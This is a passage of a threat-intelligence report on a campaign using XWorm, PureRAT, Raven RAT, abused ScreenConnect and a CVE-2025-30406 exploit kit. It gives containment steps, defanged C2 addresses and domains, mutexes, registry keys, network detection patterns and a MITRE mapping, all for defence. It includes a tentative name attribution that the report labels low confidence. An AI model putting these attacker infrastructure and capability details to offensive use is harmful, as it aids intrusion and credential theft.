- `NTUSER.DAT` registry hive files were also recovered from the staging server alongside the credential databases. NTUSER.DAT is a Windows user registry hive containing saved application credentials, browser data, and account settings from a specific user's machine. Their presence on the operator's staging server suggests active exfiltration of victim registry hives, credential harvesting that goes beyond bulk list usage. This is consistent with Initial Access Broker (IAB) behavior: gaining deep access to victim machines, harvesting identity material, and staging it for later monetization or resale.

The targeting profile centres on corporate O365 and BEC, cryptocurrency users (Coinbase 65k, crypto leads 135k), ISP subscribers (Comcast 151k), education and nonprofit (857k), Gmail (618k) and Yahoo (129k).

---

## 10. Incident Response Guidance
{: .hl-tier-2}
{: .hl-tab-indicators}

### Priority 1: Immediate Containment

Isolating affected systems prevents lateral movement to other network resources while preserving forensic state for investigation. Avoid powering off systems with potential volatile memory evidence.

Blocking the confirmed C2 infrastructure means immediate network blocks for `185[.]49[.]126[.]140` on all ports, `74[.]0[.]42[.]25`, `74[.]0[.]42[.]162`, `74[.]0[.]42[.]44`, and `185[.]49[.]126[.]97`. Any connection to `185[.]49[.]126[.]140` on ports 5000, 8000, 8041, 443, 56001, 56002, or 56003 is confirmed malicious.

The operator domains to block are `adminxyzhosting[.]com`, `chainconnects[.]net`, and MODERATE-confidence domains `wireon[.]work[.]gd` and `ledno[.]net`. `ziadxyzhosting[.]com` and `ziadverisontwo[.]com` are LOW, hunt only: I hold them on a naming pattern alone, so do not block them.

A ScreenConnect audit enumerates all sessions relaying through `adminxyzhosting[.]com:8041`. Any session connected to this relay represents confirmed attacker access. All 500 operator-generated session links share the same static RSA public key (2048-bit). Matching this key in ScreenConnect configuration identifies attacker-established sessions.

Credential rotation should prioritize accounts with elevated privileges, domain administrator access, and any service accounts accessible from potentially affected systems.

### Priority 2: Investigation

Deploy detection signatures from the [detection file]({{ "/hunting-detections/opendirectory-74-0-42-25-20260316-detections/" | relative_url }}). Hunt for:

- Mutex `5tK099W0Z6AMZVxQ` in process memory (XWorm)
- Registry key `HKCU\SOFTWARE\XWorm`
- Registry key `HKCU\Software\Microsoft\Windows\CurrentVersion\Run\vlctask`
- Registry key `HKCU\Software\Microsoft\Windows\CurrentVersion\Run\WindowsService`
- File `%TEMP%\test_debug.txt` (ScreenConnect dropper debug log)
- Outbound TCP to `185[.]49[.]126[.]140:56001/56002/56003` with `\x04\x00\x00\x00` preamble (PureRAT)
- ScreenConnect processes with parent process `wscript.exe` or `msiexec.exe`

Conduct network-wide threat hunt for lateral movement and persistence indicators across all endpoints and servers.

### Priority 3: Scope Assessment

Determine the full extent of compromise: affected systems, data accessed, credentials potentially captured by keylogger or browser theft plugin, whether the XWorm ransomware module was deployed, whether PureHVNC established hidden browser sessions against financial or email accounts.

Assess whether any of the 9.1M credential pairs in the operator's database include accounts from the affected environment, particularly Office 365 accounts.

### Priority 4: Remediation Approach

Persistence mechanisms identified in this campaign are user-space (Registry Run keys, ScreenConnect service). Full system rebuild is not categorically required, but is the higher-confidence remediation path.

On ScreenConnect, because it is a legitimate application, standard malware removal tools may not uninstall it. Targeted removal of the ScreenConnect installation is required, specifically any session connected to `adminxyzhosting[.]com`.

For credential reset scope, assume any credentials entered on affected systems since the estimated infection date were captured by XWorm's keylogger.

---

## 11. Defensive Hardening Recommendations
{: .hl-tier-2}
{: .hl-tab-indicators}

### Security Control Gaps This Campaign Exploits

On endpoint behavioral monitoring, XwormLoader's reflective PE loading and the Aspdkzb fileless chain both bypass signature-based antivirus. Behavioral endpoint detection watching for `VirtualAlloc(PAGE_EXECUTE_READWRITE)` followed by `CreateThread` would catch XwormLoader's injection, and `Assembly.Load()` calls from obfuscated .NET assemblies should trigger investigation.

**Application control and execution restrictions:** `Attachment.vbs` requires the Windows Script Host (`wscript.exe`) to execute. Environments with script execution restrictions (blocking `.vbs` execution or requiring signed scripts) would prevent this delivery vector. PowerShell constrained language mode would reduce the effectiveness of `puf.ps1`/`sync.ps1` fileless droppers.

On remote access software inventory, ConnectWise ScreenConnect is abused here because it is allow-listed in many environments. Maintaining an authorized remote access software inventory and alerting on unauthorized installations, specifically those connecting to non-corporate relay servers, would catch this vector.

On DNS monitoring, the DGA behavior in `vlc_boxed.exe` generates unusual DNS queries through `svchost.exe`. Monitoring DNS for algorithmically generated domain names, particularly from process contexts inconsistent with normal DNS activity, provides detection coverage.

On network egress filtering, all four C2 services converge on `185[.]49[.]126[.]140`. Perimeter egress filtering with IP reputation blocking would disrupt all four families at once, and the PureRAT `\x04\x00\x00\x00` preamble is detectable at the network layer before TLS encryption.

On credential stuffing defenses, BAK3R's approach of 25 concurrent SMTP AUTH attempts is detectable at the email gateway. Rate limiting on SMTP AUTH, combined with anomalous authentication monitoring for Office 365, meaning multiple failed attempts followed by success from unusual source IPs, provides defense in depth.

On CVE-2025-30406 patching, any ASP.NET application with internet-facing endpoints should audit its `web.config` for hardcoded `machineKey` values and confirm every instance is patched. The `generator` value `3FE2630A` is path-derived and unique to one application instance, so its presence in an environment's ASP.NET configuration confirms that environment is the specific target of this exploit kit.

### Process Maturity

**Detection rule deployment:** The [detection file]({{ "/hunting-detections/opendirectory-74-0-42-25-20260316-detections/" | relative_url }}) contains YARA rules, Sigma rules, Suricata signatures, EDR queries, and SIEM queries covering the key IOCs and behavioral patterns from this campaign.

On threat hunting coverage, the MITRE ATT&CK techniques in this campaign (see Appendix A) span 13 tactics. Hunting coverage for T1620 (Reflective Code Loading) and T1497 (Virtualization/Sandbox Evasion) would give early detection of XwormLoader and `vlc_boxed.exe` respectively.

---

## 12. Confidence Levels Summary
{: .hl-tier-2}
{: .hl-tab-confidence}

### DEFINITE (Direct evidence, no ambiguity)

- XWorm V5.6 family identification: full decompilation; C2 config decrypted
- PureHVNC family identification: internal name `PureHVNC_GUI` in config file
- Raven RAT family identification: full source code recovered
- ScreenConnect abuse: DomainTools Iris HTTP server header confirmed
- `185[.]49[.]126[.]140` as active C2 for XWorm (port 5000), PureHVNC (port 8000), PureRAT (ports 56001-56003), ScreenConnect (ports 443/8041)
- `74[.]0[.]42[.]25` as open directory/staging server
- Operator handle `Steffz`: hardcoded in `vicTest.exe` DFM
- Panel build date 2025-04-13: binary metadata
- Canva account name `Stefan Yosifov`: XMP metadata value in `Main.dfm` (artifact value only; real-world identity not confirmed)
- BAK3R attribution to `@BAK34_TMW`: source code attribution string
- Ransomware module presence (103KB embedded resource in `Xworm_V5.6.exe`)
- vlc_boxed.exe sandbox environment detection: `behavioral sandbox\dll_log.txt` path probe at T+1s

### HIGH (Strong evidence, minor gaps)

- PureRAT v4.1.9 family identification: 88% (11 of 11 published signatures matched)
- `@ZeroTraceDevOfficial` Telegram as operator channel: binary artifacts + CYFIRMA independent corroboration
- `monroe31s` GitHub as operator account: CYFIRMA confirmed
- AS40662 attribution for 74.0.42.x cluster: 3-source cross-validation, ROA-validated
- `adminxyzhosting[.]com` WHOIS and PTR: retrieved and confirmed
- Aspdkzb loader chain delivers PureRAT v4.1.9: extraction chain confirmed
- XwormLoader reflective loading of XWorm payload: full reverse engineering
- `steffz` in ZeroTrace portfolio: CYFIRMA independent corroboration
- Compiler: Embarcadero Delphi 12.0 Athens Enterprise, PE header analysis
- PureRAT TLS cert `NotBefore: 2024-11-21`, certificate extracted from binary
- CVE-2025-30406 exploit kit structure: consistent with CISA KEV and Huntress documentation
- DGA behaviour in vlc_boxed.exe: dynamically confirmed via DNS queries

### MODERATE (Reasonable evidence, notable gaps)

- AS834/IPXO as C2 hosting provider: IPinfo + BGP.he.net agreement; AS199654 discrepancy noted and explained
- Bulletproof hosting characterization for AS834: 3 of 6 indicators present; not definitive
- wireon[.]work[.]gd as PureRAT fallback domain: DNS timeline correlation
- puf.ps1/sync.ps1 payloads as Aspdkzb-family: size correlation; inner PE not extracted
- Infrastructure attribution to ZeroTrace (72%): digital identity artifacts + 1 Tier 2 source; ZeroTrace components confirmed, broader campaign scope inferred

### LOW (Weak or circumstantial evidence)

- Stefan Yosifov as real-world identity: single source (XMP metadata), no corroboration
- ledno[.]net as actor-controlled domain: PTR function confirmed; direct C2 role unconfirmed
- Raven RAT C2 IP as 185[.]49[.]126[.]140 (port 8777): inferred from infrastructure pattern; unconfirmed
- ziadxyzhosting[.]com and ziadverisontwo[.]com as actor-controlled: naming pattern only; WHOIS unavailable; hunt only, never block
- "Two-person operation" (Steffz + Ziad) hypothesis: naming pattern evidence; an open possibility, not a finding

### INSUFFICIENT (Cannot assess with available evidence)

- vlc_boxed.exe inner payload family: Enigma Virtual Box prevents static analysis; DGA domains not captured
- PureRAT mutex name and persistence flag: ProtoBuf decode not completed
- DGA domain names generated by vlc_boxed.exe: not captured; available for future extraction
- Bulletproof hosting characterization for AS40662: new ASN; no reputation history

---

## 13. FAQ
{: .hl-tier-2}
{: .hl-tab-confidence}

**Q1: "Should we assume the XWorm ransomware module has already been deployed?"**
Short answer: No, but the capability exists and there is no warning before deployment.

The ransomware module is delivered via the ENC/DEC plugin interface from the operator's panel. The operator must manually push it. If XWorm is detected on a system, the priority is isolation before the operator notices, not waiting to confirm whether ransomware has been activated. The embedded module's presence (`XWorm.Ransomware.resources` as a binary resource in the builder) is confirmed; deployment to any individual victim is operator-dependent.

---

**Q2: "ScreenConnect is an approved remote access tool in our environment. How do we distinguish legitimate use from this threat?"**
Short answer: By the relay server and session key, not the software itself.

Legitimate ScreenConnect deployments connect to an organization's own relay server (typically a subdomain of the organization's domain or a ScreenConnect-hosted relay). Attacker-established sessions in this campaign route through `adminxyzhosting[.]com:8041`. Additionally, all 500 attacker-generated session links share the same static RSA public key (documented in Section 10 investigation guidance). Auditing ScreenConnect sessions for non-corporate relay servers and unknown RSA keys identifies attacker-established access.

---

**Q3: "The PureRAT C2 ports 56001-56003 are unusual. Can we just block these ports?"**
Short answer: Yes, and doing so disrupts PureRAT entirely. But this is not sufficient alone.

PureRAT strictly uses ports 56001-56003 for this build (tried in sequence on reconnect). Blocking these ports at the perimeter eliminates PureRAT C2 traffic from this build. However, XWorm uses port 5000, PureHVNC uses port 8000, and ScreenConnect uses ports 443 and 8041. The most efficient single action is blocking `185[.]49[.]126[.]140` entirely, which disrupts all four families simultaneously.

---

**Q4: "The validationKey in the CVE-2025-30406 exploit kit: does this mean a specific environment was targeted?"**
Short answer: Only if the generator value `3FE2630A` matches a value in the target's web.config.

The generator value is mathematically derived from the physical path of the web application on the server's filesystem. If an ASP.NET application's `web.config` produces a `generator` value of `3FE2630A`, that application is the specific target of this exploit kit. This value is unique to one application instance; most environments will not match it. Any organization operating Gladinet CentreStack or Triofox should patch regardless of this specific campaign.

---

**Q5: "The operator's name 'Stefan Yosifov' was found. Does this mean we can attribute this to a specific person?"**
Short answer: No. Treat it as an investigative lead, not confirmed attribution.

The name was recovered as the `pdf:Author` XMP metadata field from a Canva account that created the Raven RAT logo. This is a single-source artifact with no independent corroboration in accessible open-source intelligence. The Canva metadata reflects the account name, not necessarily the actual developer's legal name. This should be treated as a lead for further OSINT investigation, not as a legal or definitive attribution. Confidence for this as a real-world identity: LOW.

---

**Q6: "The toolkit has been active for 16+ months. Why wasn't it detected earlier?"**
Short answer: The combination of legitimate software abuse, fileless loading, and novel undocumented samples made detection difficult.

Key factors: (1) ScreenConnect is a legitimate application. Most security tools do not flag it as malicious. (2) The PureRAT samples (`Faidowra.dll`, `Zvafsyattl.exe`) were not in public sandbox databases at analysis date, meaning hash-based detection was unavailable. (3) The Aspdkzb three-stage loader chain was undocumented. No published signatures existed. (4) The C2 server `185[.]49[.]126[.]140` had no prior public intelligence, meaning IP reputation tools did not flag it. This underscores why behavioral detection and threat hunting are necessary complements to signature-based approaches.

---

**Q7: "Should we report this to law enforcement?"**
Short answer: That is an organizational decision outside the scope of this third-party report.

I document confirmed malicious infrastructure here and provide IOCs for defensive action. Decisions about law enforcement reporting involve legal, jurisdictional, and organizational considerations that are organization-specific. The evidence quality in this report (particularly the digital identity artifacts and infrastructure documentation) may be of investigative value.

---

## 14. IOCs
{: .hl-tier-2}
{: .hl-tab-indicators}

The complete machine-readable IOC feed is available in the structured JSON format:

**IOC Feed:** [{{ "/ioc-feeds/opendirectory-74-0-42-25-20260316-iocs.json" | relative_url }}]({{ "/ioc-feeds/opendirectory-74-0-42-25-20260316-iocs.json" | relative_url }})

**IOC Summary:**

- File hashes (SHA256): 34 samples across all families
- Network IOCs (confirmed DEFINITE): C2 IP `185[.]49[.]126[.]140` (7 ports), staging IPs `74[.]0[.]42[.]25`, `74[.]0[.]42[.]162`, `74[.]0[.]42[.]44`, `185[.]49[.]126[.]97`, domains `adminxyzhosting[.]com`, `chainconnects[.]net`
- Network IOCs (MODERATE confidence): `wireon[.]work[.]gd`, `ledno[.]net`
- Network IOCs (LOW, hunt only, never block): `ziadxyzhosting[.]com`, `ziadverisontwo[.]com` (naming pattern only; not confirmed operator-controlled)
- Host IOCs: Mutexes `5tK099W0Z6AMZVxQ` (XWorm) and `x` (Raven RAT); Registry keys (3 confirmed); PureRAT TLS CN `Ayzyqztcoa`
- Behavioral indicators: TCP preamble `\x04\x00\x00\x00` (PureRAT); XWorm protocol separator `<Xwormmm>` in memory/traffic
- Protocol strings: `<Xwormmm>`, `USB.exe`, `New Clinet :`  (XWorm Telegram notification typo)

**High-Reliability Detection Anchors:**

- `**Plugins Removed!`, `**Modified successfully!`, `**Plugin Error! ` and `**Content-length: 5235`: four status messages in the XWorm client stub's own code, stored as plaintext UTF-16 and present in the triage strings of all seven stubs from this directory; they are not part of the encrypted settings, so a change of C2, key or mutex does not remove them
- `**5tK099W0Z6AMZVxQ`: the mutex of `XClient.exe`, plaintext in that stub; also its AES key derivation seed; it is set per build, and I found it in the triage strings of only that one of the seven stubs, so it identifies that build and is not a family anchor
- `**\x04\x00\x00\x00`: PureRAT TCP preamble; appears before TLS handshake on ports 56001-56003; network-detectable before encryption
- `**Faidowra.IO.ModelConfiguration`: PureRAT v4.1.9 namespace; specific to this build's deobfuscation
- `**Ayzyqztcoa`: PureRAT TLS certificate CN; auto-generated per build; unique to this campaign instance
- `**%TEMP%\test_debug.txt`: ScreenConnect dropper debug artifact; contains timestamps and HTTP status codes; OPSEC failure indicator

---

## 15. Detections
{: .hl-tier-2}
{: .hl-tab-indicators}

**Detection Rules File:** [{{ "/hunting-detections/opendirectory-74-0-42-25-20260316-detections/" | relative_url }}]({{ "/hunting-detections/opendirectory-74-0-42-25-20260316-detections/" | relative_url }})

**Detection coverage includes:**

- **YARA rules:** File-based detection for XWorm client stubs, the XWorm V5.6 builder, XwormLoader, PureRAT v4.1.9 (Faidowra.dll), Aspdkzb loader cluster, Raven RAT (vicTest.exe and RavenOriginalStub.exe), CVE-2025-30406 exploit kit
- **Sigma rules:** Log-based behavioral detection for XWorm Registry writes, vlc_boxed.exe persistence, ScreenConnect silent install via wscript, PureRAT TCP preamble pattern, XwormLoader reflective load behaviors
- **Suricata signatures:** Network detection for XWorm C2 traffic (port 5000, `<Xwormmm>` separator), PureRAT C2 (TCP preamble + TLS pattern on 56001-56003), ScreenConnect relay to `adminxyzhosting[.]com`
- **EDR queries:** Behavioral queries for registry-based persistence, wscript spawning msiexec, PowerShell fileless execution patterns, VirtualAlloc+CreateThread sequences
- **SIEM queries:** Common SIEM platform queries for network connections to C2 infrastructure and behavioral indicators

---

## 16. Appendix A: MITRE ATT&CK Mapping
{: .hl-tier-2}
{: .hl-tab-chain}


| Tactic               | Technique ID | Technique Name                             | Component                                                            | Confidence |
| -------------------- | ------------ | ------------------------------------------ | -------------------------------------------------------------------- | ---------- |
| Resource Development | T1583.001    | Acquire Infrastructure: Domains            | chainconnects[.]net, adminxyzhosting[.]com                               | HIGH       |
| Resource Development | T1588.001    | Obtain Capabilities: Malware               | XWorm V5.6, PureRAT v4.1.9                                           | HIGH       |
| Initial Access       | T1566.001    | Phishing: Spearphishing Attachment         | Attachment.vbs                                                       | HIGH       |
| Initial Access       | T1190        | Exploit Public-Facing Application          | CVE-2025-30406 exploit.py                                            | HIGH       |
| Execution            | T1059.001    | PowerShell                                 | puf.ps1, sync.ps1; XWorm DW command                                  | HIGH       |
| Execution            | T1059.005    | Visual Basic                               | Attachment.vbs                                                       | HIGH       |
| Execution            | T1218.007    | Msiexec                                    | ScreenConnect silent install                                         | HIGH       |
| Persistence          | T1547.001    | Registry Run Keys / Startup Folder         | Raven WindowsService; vlc_boxed vlctask                              | HIGH       |
| Privilege Escalation | T1548.002    | Bypass UAC                                 | Attachment.vbs runas; XWorm UACFunc                                  | MODERATE   |
| Defense Evasion      | T1055.002    | PE Injection                               | XwormLoader reflective PE injection                                  | HIGH       |
| Defense Evasion      | T1027        | Obfuscated Files or Information            | XWorm AES config; ConfuserEx on Aspdkzb                              | HIGH       |
| Defense Evasion      | T1027.002    | Software Packing                           | BoxedApp SDK on PureRAT.exe; Enigma VB on vlc_boxed.exe              | HIGH       |
| Defense Evasion      | T1620        | Reflective Code Loading                    | XWorm FM command AppDomain.Load; Aspdkzb Assembly.Load               | HIGH       |
| Defense Evasion      | T1036.005    | Match Legitimate Name or Location          | XwormLoader LDR path spoof; calc.exe; vlc_boxed.exe                  | HIGH       |
| Defense Evasion      | T1497.001    | System Checks (Sandbox Evasion)            | XWorm ip-api.com hosting environment query                           | HIGH       |
| Defense Evasion      | T1497.001    | System Checks (Sandbox Evasion)            | vlc_boxed.exe behavioral sandbox detection (file path probe)         | HIGH       |
| Defense Evasion      | T1070.004    | File Deletion                              | XWorm Uninstaller bat-based self-delete                              | HIGH       |
| Credential Access    | T1056.001    | Keylogging                                 | XWorm keylogger; Raven GetAsyncKeyState polling                      | HIGH       |
| Credential Access    | T1110.004    | Credential Stuffing                        | BAK3R Office 365 SMTP stuffing                                       | HIGH       |
| Discovery            | T1082        | System Information Discovery               | XWorm INFO beacon (CPU/GPU/RAM/OS/arch)                              | HIGH       |
| Discovery            | T1518.001    | Security Software Discovery                | XWorm Antivirus() WMI SecurityCenter2 query                          | HIGH       |
| Collection           | T1113        | Screen Capture                             | XWorm $Cap; Raven GDI+ PNG; PureHVNC                                 | HIGH       |
| Collection           | T1005        | Data from Local System                     | Raven wallet theft (Exodus/Atomic/Guarda/Wasabi)                     | HIGH       |
| Collection           | T1115        | Clipboard Data                             | XWorm Clipper, crypto address replacement                           | HIGH       |
| Command and Control  | T1219        | Remote Access Software                     | ScreenConnect ConnectWise v23.2.9 abuse                              | HIGH       |
| Command and Control  | T1573.002    | Encrypted Channel: Asymmetric Cryptography | PureRAT 4096-bit RSA cert pinning; ScreenConnect RSA                 | HIGH       |
| Command and Control  | T1568.002    | Dynamic Resolution: DGA                    | vlc_boxed.exe DGA behavior confirmed dynamically                     | HIGH       |
| Command and Control  | T1105        | Ingress Tool Transfer                      | XWorm LN/DW commands; ScreenConnect file transfer                    | HIGH       |
| Lateral Movement     | T1091        | Replication Through Removable Media        | XWorm USB.exe spreading                                              | HIGH       |
| Lateral Movement     | T1021.005    | Remote Services: VNC                       | PureHVNC; ScreenConnect RMM; Raven HVNC                              | HIGH       |
| Exfiltration         | T1041        | Exfiltration Over C2 Channel               | XWorm screenshot/keylog/system data via C2                           | HIGH       |
| Impact               | T1486        | Data Encrypted for Impact                  | XWorm ransomware module (ENC/DEC plugin, on-demand)                 | HIGH       |
| Impact               | T1498.001    | Direct Network Flood                       | XWorm StartDDos HTTP slow-POST flood                                 | HIGH       |
| Impact               | T1491.001    | Internal Defacement                        | XWorm Shosts, hosts file overwrite                                  | HIGH       |


---

## 17. Appendix B: Research References
{: .hl-tier-2}
{: .hl-tab-confidence}

**XWorm V5.6:**

- Trellix (2025): XWorm V5.6 technical analysis, AES-256 ECB config, Telegram notification, ransomware module documentation
- Cofense (2025): XWorm global detection volume and campaign tracking
- CloudSEK (2024-2025): "XWorm V5.6 cracked builder distribution and supply-chain compromise", documents 18,000+ device compromises from trojanized builder; cracked V5.6 proliferation post-developer departure

**PureRAT v4.1.9 / ResolverRAT:**

- Netresec (August 2025): "PureRAT = ResolverRAT = PureHVNC", `\x04\x00\x00\x00` TCP preamble, TLS `NotAfter: 9999-12-31`, ports 56001-56003, TLS 1.0 architecture
- Check Point Research (2025): PureRAT v4.1.9 analysis, version string, Base64→GZip→ProtoBuf config, TLS cert pinning, .NET Reactor 6.x
- Fortinet (2025): PureRAT technical analysis, config encoding, .NET Reactor obfuscation corroboration
- Morphisec (April 2025): "ResolverRAT", coins alias for same codebase; healthcare/pharmaceutical targeting
- Derp.ca (community researcher blog, Tier 3): 86-type ProtoBuf union, 20-40 second heartbeat, 4-byte length prefix, campaign tag "Default"

**Raven RAT / ZeroTrace:**

- CYFIRMA (2025): "Raven Stealer Unmasked", ZeroTrace Team identity, `@ZeroTraceDevOfficial`, `monroe31s`, `steffz` handle in Octalyn Stealer builder artifacts
- GitHub: `monroe31s/Raven-RAT`, github[.]com/monroe31s/Raven-RAT; created 2025-05-01; 7 stars, 5 forks; `@ZeroTraceDevOfficial` Telegram link confirmed

**ConnectWise ScreenConnect Abuse:**

- CyberProof (2025): ScreenConnect documented as frequently abused legitimate remote tool in 2024-2025, appearing across active threat reports involving legitimate RMM/RAT abuse; SSA impersonation phishing pattern documentation

**CVE-2025-30406:**

- CISA KEV Catalog (April 2025): CVE-2025-30406 added to Known Exploited Vulnerabilities, [cisa.gov/known-exploited-vulnerabilities-catalog](https://www.cisa.gov/known-exploited-vulnerabilities-catalog)
- NVD/CVE: CVE-2025-30406, CVSS 9.0; Gladinet CentreStack and Triofox affected products
- Huntress (April 2025): CVE-2025-30406 technical analysis, seven confirmed organizational compromises; CL0P ransomware group exploitation documented
- ysoserial.net documentation: `pwntester/ysoserial.net`, `TextFormattingRunProperties` gadget chain documentation

**Infrastructure:**

- IPinfo.io: ASN lookup data for AS834 (IPXO LLC), AS40662 (Layer7 Technologies Inc)
- BGP.he.net: PTR record confirmation for `adminxyzhosting[.]com` to `185[.]49[.]126[.]140`; ROA validation for AS40662; /24 co-host enumeration for `185[.]49[.]126[.]0/24`
- CleanTalk (cleantalk.org/blacklists/as834): AS834 spam tracking

---

## License
{: .hl-tier-2}
{: .hl-tab-confidence}

© 2026 Joseph, The Hunters Ledger. Licensed under [CC BY 4.0](https://creativecommons.org/licenses/by/4.0/), free to republish and adapt, including commercially, with attribution to The Hunters Ledger and a link to the original.
